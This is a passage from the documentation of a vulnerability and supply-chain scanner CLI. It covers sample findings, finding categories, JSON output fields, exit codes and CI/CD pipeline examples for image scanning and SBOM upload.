C cicd-poisoning     /app/.github/workflows/ci.yml         12  HIGH      [github-actions] action pinned to mutable branch ref — uses: actions/checkout@main
L lockfile-integrity /app/package-lock.json                 -  HIGH      lodash: integrity uses SHA-1 (broken) — regenerate lockfile with npm ≥ 5 to get SHA-512

G = GlassWorm (invisible/zero-width character injection)
D = Dependency Confusion (private package resolvable from public registry)
M = Malicious Install (dangerous command in lifecycle hook)
C = CI/CD Poisoning (pipeline configuration attack pattern)
L = Lock File Integrity (weak hash or manifest/lockfile drift)

Local findings: 6 (1 glassworm, 2 dep-confusion, 1 malicious-install, 1 cicd-poisoning, 1 lockfile-integrity)
```

### JSON Output (`--format json`)

Only JSON is written to stdout (includes both vulnerability results and local findings under `localFindings`). Progress logs go to stderr, so pipe processing works cleanly.

Each entry under `results[]` carries `sourcePackage`, `category` (see [Non-runtime packages](package-detection.md#non-runtime-packages)) and `scope` (`excluded` for a dev/test-only dependency, or a non-runtime OS package) so a script can group by source package itself; results keep full per-binary-package granularity rather than the table's collapsed rows. `--runtime-only` drops results on non-runtime packages here too, matching the table and the exit code. `summary.aggregatedFindings` gives the collapsed count (one per source package + vulnerability) without requiring that regrouping, and `summary.uncheckedPackages` the number of packages whose search failed (see [When heretix-api refuses a search](#when-heretix-api-refuses-a-search)). `coverage` names what heretix-api could not judge: `unknownBuild` (`package`, `version`, `reason`) and `noData` (`ecosystem`, `packages`).

Each vulnerability carries heretix-api's fix and distro fields as returned (empty string when the API has none):

| Field | Meaning |
|---|---|
| `fixedVersion` | The version that resolves this finding, when the source states one |
| `distroPriority` | The distro's own rating of this CVE for the matched package, verbatim — Ubuntu priority (`negligible`…`critical`), Debian urgency (`unimportant`…`high`), or Red Hat impact (`low`…`critical`). Can differ from the CVE-wide `severity` |
| `fixStatus` | Whether a fix will come for an unfixed package: `affected`, `deferred`, `will_not_fix`, `out_of_support`, `under_investigation`. From Red Hat VEX and the Debian security tracker only. Treat an unknown value like `affected` — heretix-api may add more |
| `fixStatusDetail` | The source's own wording for `fixStatus` (e.g. `Will not fix`, or the Debian tracker's tag and note) |

## Exit Codes

| Code | Meaning |
|---|---|
| `0` | No vulnerabilities, malware, or local findings (or a successful `collect`, `submit` or `upload`) |
| `1` | Vulnerabilities, malware, or local security findings found (for CI/CD integration) |
| `2` | Execution failure (for `remediate`, see [its exit codes](#apply-os-updates-remediate)), including a check that could not search every package (see [When heretix-api refuses a search](#when-heretix-api-refuses-a-search)): the findings shown are then incomplete. `collect` and `scan` also end with `2` when a source could not be read, e.g. a damaged RPM database: its packages are missing; or when a file could not be, e.g. a truncated `package-lock.json`: a warning names the files. So do `detect` and `scan --local-checks` when a local check failed. A file there is no permission to read is only counted in a warning and does not change the code. `collect` still writes the SBOM, so check the exit code before uploading it (`collect ... && heretix-cli upload ...`), or leave it out on purpose with `--skip` or a narrower `--scan-path`. `remediate` names such files too, but goes on |
| `130` | Stopped with Ctrl+C while packages are collected or the local checks run (`scan`, and `collect` and `detect` with `--image`): the run ends at once, after removing an image it extracted. Ctrl+C while heretix-api is searched stops the search, which ends the run as a failure (`2`); a second Ctrl+C ends it with `130` |

## CI/CD Examples

### Live System Scan

```bash
export HERETIX_API_KEY=your-secret-key
sudo -E heretix-cli scan --api-url http://heretix-api:5000 --severity 7.0 --format json > /dev/null
case $? in
  0) ;;
  1) echo "High severity vulnerabilities found!"; exit 1 ;;
  *) echo "The scan failed or is incomplete"; exit 2 ;;
esac
```

### Docker Image Scan (post-build check)

```bash
docker build -t myapp:latest .
heretix-cli scan --image myapp:latest --api-url http://heretix-api:5000 --api-key your-secret-key --severity 7.0
```

### Full Scan Including Dockerfile Base Image

```bash
heretix-cli scan --image myapp:latest --dockerfile ./Dockerfile \
  --api-url http://heretix-api:5000 --api-key your-secret-key --severity 7.0 --format json > vuln-report.json
```

### Track an Image in heretix-management

`scan` gives a pass/fail result in the pipeline itself. To keep the findings in heretix-management instead, where they are tracked across builds, collect and upload:

```bash
docker build -t myapp:latest .
heretix-cli collect --image myapp:latest --name myapp --output sbom.json
heretix-cli upload sbom.json   # HERETIX_MANAGEMENT_URL and HERETIX_MANAGEMENT_TOKEN set as CI secrets
```

A fixed `--name` keeps every build updating the same asset rather than creating one per tag.

### Dependabot Integration (GitHub Actions)

```yaml
- name: Collect packages
  run: heretix-cli collect --output sbom.json

- name: Submit to GitHub Dependency Graph
  run: heretix-cli submit sbom.json
  env:
    GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
    # GITHUB_REPOSITORY, GITHUB_SHA, GITHUB_REF, GITHUB_RUN_ID are set automatically
```

Once submitted, Dependabot analyses the snapshot and generates vulnerability alerts for any package with a known CVE.
